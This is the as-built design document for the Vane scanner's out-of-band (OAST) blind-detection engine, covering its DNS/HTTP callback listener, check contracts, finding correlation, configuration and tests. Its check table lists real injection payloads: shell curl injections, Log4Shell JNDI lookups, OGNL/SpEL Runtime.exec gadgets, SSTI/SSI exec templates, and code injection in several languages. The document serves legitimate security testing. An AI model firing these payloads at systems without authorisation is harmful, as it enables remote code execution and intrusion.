# OAST & Blind Detection — As-Built (Phase 3)

This documents the out-of-band engine **as it exists in code today**. Blind
bugs (SSRF, blind XXE, blind command injection, Log4Shell-style JNDI, language
code injection) never change the response body. The only reliable proof is a
callback to a listener we control. Phase 3 adds that listener, the payload
algebra around it, the first four blind checks, and late correlation into the
report; Phase 4c extends the corpus to five runtime code-injection checks,
Phase 4i adds OGNL/SpEL gadget-chain probes plus expanded JNDI lookup
variants (see [`14-gadgets.md`](14-gadgets.md)), and Phase 5e adds SSTI
template-execution and SSI directive OAST checks (see
[`16-check-corpus.md`](16-check-corpus.md)).

Data flow, one line:

```
page → derive insertion points → blind check mints unique callbacks →
inject payloads (HTTP/DNS/XML/shell) → OastServer records interactions →
check waits once → in-flight findings + end-of-scan late correlation → report
```

## 1. Contracts (`vane-core/src/oast.rs`)

The domain crate stays I/O-free; `vane-oast` owns the sockets.

```rust
pub struct OastSpec {              // what the callback proves
    pub issue_def_id: u32,
    pub url: String,               // finding anchor
    pub parameter: Option<String>,
    pub detail: String,
}

pub struct OastPayload {           // the injected addresses
    pub id: String,                // 12 hex chars, unique per mint
    pub domain: String,            // "<id>.<zone>"
    pub url: String,               // HTTP callback URL
    pub authority: String,         // "host:port" for shell payloads
}

pub trait Oast: Send + Sync {
    fn mint(&self, spec: OastSpec) -> OastPayload;
    fn timeout(&self) -> Duration;
    fn wait_any<'a>(&'a self, ids: &'a [String], timeout: Duration) -> OastWaitFuture<'a>;
    fn late_interactions(&self) -> Vec<(OastSpec, Vec<OastInteraction>)>;
}
```

Design properties, inherited from `AuditHttp`:

- **Checks cannot start, stop, or reconfigure the listener.** They mint and
  wait; the runner owns the server and its lifecycle.
- **Bindings are recorded at mint time.** If a callback arrives after the
  check returned, the runner still knows which issue, URL, and parameter it
  belongs to.
- **One id per payload, one payload per (issue, insertion point).** Callback
  evidence is attributable even when hundreds of probes are in flight.

`ActiveCheckContext` gained two fields: `insertion_points` (the full derived
set, for Request-scope blind checks that fan out then wait once) and
`oast: Option<&dyn Oast>` (None when OAST is disabled). `ActiveCheck` gained
`uses_oast()` (default `false`) so the runner only starts a listener when a
selected check needs one.

## 2. The listener (`vane-oast/src/lib.rs`)

`OastServer::start(&OastConfig)` binds two ephemeral loopback sockets and
spawns two loops. The wire format is hand-rolled — the engine only needs to
parse a DNS question and answer `NOERROR`, so no DNS crate is in the trust
path.

| Listener | Behaviour |
|---|---|
| UDP DNS | Parses the QNAME, extracts the first label (payload id), records `{protocol: "dns", detail: qname}`, answers `NOERROR` echoing the transaction id. |
| TCP HTTP | Reads request headers, extracts the id from the first path segment **or** the first `Host` label, records `{protocol: "http", detail: "GET /…"}`, answers `200 ok`. |

Payload address selection:

- **Loopback (default):** `url = http://127.0.0.1:<port>/<id>`; the id rides in
  the path. `domain = <id>.<zone>` is still minted for DNS sinks. This is what
  local fixtures and tests use.
- **Advertised host:** set `[oast] advertised_host = "198.51.100.10:8080"`
  (or a DNS name). Then `url = http://<id>.<zone>:8080/` and the id is in the
  hostname. This is required for real remote targets, alongside a wildcard DNS
  record pointing `*.<zone>` at the listener.

`wait_any` polls the interaction store every 20 ms until one of the supplied
ids fires or the deadline passes, then marks those ids reported. Everything
still unreported is returned by `late_interactions()` after the active stage.

## 3. The checks (`vane-checks/src/blind_checks.rs`)

All thirteen are `CheckScope::Request`: they iterate `ctx.insertion_points`, send
their probes, and wait once per request (not once per parameter).

| Check | `id()` | typeIndex | Phase | Sink | Payload |
|---|---|---|---|---|---|
| SSRF | `ssrf.oast` | 3146256 | A2 | URL-ish params (`url`, `redirect_uri`, `callback`, values already starting `http://`…) | callback URL |
| blind XXE | `xxe.oast` | 1049600 | A2 | whole XML body | DOCTYPE entity with `SYSTEM "<callback>"` referenced in the root element |
| blind command injection | `cmdi.oast` | 1048832 | A3 | query/body/cookie/JSON/header points | `;curl <callback>;` and `\|curl <callback>\|` |
| Log4Shell-style | `log4shell.jndi` | 3146240 | A3 | `User-Agent`/`Referer`/`X-Forwarded-For` + all params | 7 lookups: `ldap`, `ldaps`, `rmi`, `dns`, `${lower:j}`, `${lower:l}${lower:d}ap`, `${env:VANE:-j}ndi` |
| OGNL gadget chain | `ognl.gadget` | 1052448 | A3 | all non-path/non-body points (incl. headers) | `%{@java.net.InetAddress@getByName('<domain>')}`, `@java.lang.Runtime@getRuntime().exec('curl <url>')` and a chained variant, `${@java.net.InetAddress@...}` |
| SpEL gadget chain | `spel.gadget` | 1052448 | A3 | all non-path/non-body points (incl. headers) | `${T(java.net.InetAddress).getByName('<domain>')}`, `${T(java.lang.Runtime).getRuntime().exec('curl <url>')}`, `#{T(java.net.InetAddress)...}`, `[[${T(java.lang.Runtime)...}]]`, `${new java.net.URL('<url>')...}` |
| SSTI execution | `ssti.oast` | 1052800 | A3 | all non-path/non-body points (incl. headers) | 6 template-engine command templates (ERB `<%= system('curl <url>') %>`, Jinja2 cycler/`os.popen`, FreeMarker Execute, Velocity `$rt.exec`, Twig `filter('system')`, Mako `os.popen`) |
| SSI injection | `ssi.oast` | 9000312 | A3 | all non-path/non-body points (incl. headers) | `<!--#exec cmd="curl <url>">`, single-quoted `curl`, `<!--#exec cmd="wget -qO- <url>">` |
| PHP code injection | `codeinjection.php` | 1051648 | A3 | all non-path points | `<?php system('curl <callback>') ?>` and two function variants |
| server-side JS injection | `codeinjection.node` | 1051904 | A3 | all non-path points | `require('child_process').exec('curl <callback>')` plus `process.mainModule` and constructor-chain variants |
| Perl code injection | `codeinjection.perl` | 1052160 | A3 | all non-path points | `open(my $vane, '-\|', 'curl <callback>')`, `qx{...}`, `system(...)` |
| Ruby code injection | `codeinjection.ruby` | 1052416 | A3 | all non-path points | backticks, `%x(...)`, `system(...)` |
| Python code injection | `codeinjection.python` | 1052432 | A3 | all non-path points | `__import__('os').system('curl <callback>')` and two variants |

Encoding follows the insertion-point syntax: JSON string ranges are re-quoted
and escaped; URL/form values are spliced as-is (the HTTP stack percent-encodes
the target line); headers, cookies, and XML bodies are raw.

Callback = proof: these findings are **Certain**. The finding carries the base
exchange plus the probe exchange, and `Finding.oast` carries the interaction
(protocol, peer, detail, time).

## 4. Correlation into findings

Two paths, one fingerprint:

1. **In-flight.** The check waits `oast.timeout()` for its own ids and reports
   immediately with probe evidence.
2. **Late.** After all active checks, the runner calls `late_interactions()`.
   Each unreported binding becomes a `Finding` anchored at the original URL and
   parameter, with the interaction as evidence. Callbacks that took longer than
   the wait window are not lost.

Consolidation runs after both, so an in-flight and a late finding for the same
issue/URL/parameter merge (confidence and OAST evidence accumulate).

## 5. Configuration

```toml
[oast]
enabled = true                 # start a listener when a selected check needs it
zone = "oast.vane.test"        # payload domain suffix
advertised_host = "203.0.113.9:8080"   # empty/None = loopback path routing
wait_ms = 1200                 # per-check in-flight wait
dns_bind = "127.0.0.1:0"       # 0 = ephemeral
http_bind = "127.0.0.1:0"
```

The `medium` and `intrusive` presets enable OAST; `passive` and `light` leave
it off, and the A2 blind checks become no-ops when `ctx.oast` is `None`. A
caller that already owns a listener can pass it to
`vane_audit::run_scan_with_oast(..., Some(server))`; the tests do this so their
fixture target and the scanner share one set of ports.

## 6. Verification

- `vane-oast` unit tests: DNS question parse + `NOERROR` response with echoed
  txid, HTTP callback attribution, late-interaction survival, unique payload
  ids.
- `vane-audit/tests/e2e_oast.rs`: a fixture target with planted SSRF, shell
  execution, and JNDI lookup performs **real** HTTP GETs and **real** UDP DNS
  queries against the listener; the scan reports all three with OAST evidence.
  Blind XXE is driven directly (the crawler only issues GETs), against a
  fixture parser that resolves `SYSTEM` URLs. A third test proves every blind
  check is inert without an OAST handle.
- CLI demo: `examples/oast-demo/` contains the same kind of fixture plus a
  preset with fixed loopback listener ports. Against it, `vane scan` reports
  all three HTTP/DNS-confirmed findings and the HTML/JSON reports show the
  callbacks.
- `vane-audit/tests/e2e_gadgets.rs` + `examples/gadget-demo/`: live
  OGNL/SpEL/JNDI fixtures trigger real DNS/HTTP callbacks for the A3 gadget
  checks; medium-tier scans report all three families and a light-tier scan
  sends none. See [`14-gadgets.md`](14-gadgets.md).
- `vane-audit/tests/e2e_corpus.rs` + `examples/corpus-demo/`: live fixture SSTI
  and SSI endpoints trigger real HTTP callbacks for `ssti.oast`/`ssi.oast`
  (Phase 5e), plus direct coverage of the other new corpus checks.

The e2e suite caught a real routing bug: `parse_request_head` split the request
line on every space, so a payload containing a space (`;curl http://…`) was
truncated before the target was encoded. The parser now splits only at the
first and last space; the stack percent-encodes spaces in the target line.

## 7. Adding a new blind check

1. Add the issue definition to `issue-defs/oast.toml` (own text).
2. Implement `ActiveCheck` with `scope = Request`, `uses_oast = true`, and use
   `oast.mint(OastSpec { issue_def_id, url, parameter, detail })`.
3. Splice the payload with the insertion point's syntax, send, collect probes,
   then call the shared `correlate(...)` helper (or `wait_any` directly for a
   custom evidence shape).
4. Plant a fixture endpoint that performs the callback; assert the finding and
   its `oast` evidence.

No runner, config, or preset changes are needed.

## 8. Deliberately not built yet

- Self-hosted LDAP/SMTP catch-alls (DNS + HTTP prove the same vulnerabilities
  today; LDAP would add JNDI class-loading depth).
- Interactsh-client adapter (roadmap: run against a public OAST server in CI).
- OAST-aware `Host`-scope checks (config probes that need callbacks).
- Per-payload rate limiting / callback replay detection (not needed for
  single-scan correlation).
